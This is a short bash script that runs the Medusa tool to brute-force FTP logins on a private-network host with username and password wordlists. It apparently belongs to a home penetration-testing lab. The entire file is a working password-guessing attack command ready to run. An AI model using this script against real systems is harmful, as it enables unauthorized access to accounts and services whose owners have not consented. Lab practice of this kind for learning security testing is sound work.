#!/bin/bash

TARGET="192.168.56.20"
USERS="../wordlists/users.txt"
PASSWORDS="../wordlists/passwords.txt"

medusa -h $TARGET -U $USERS -P $PASSWORDS -M ftp
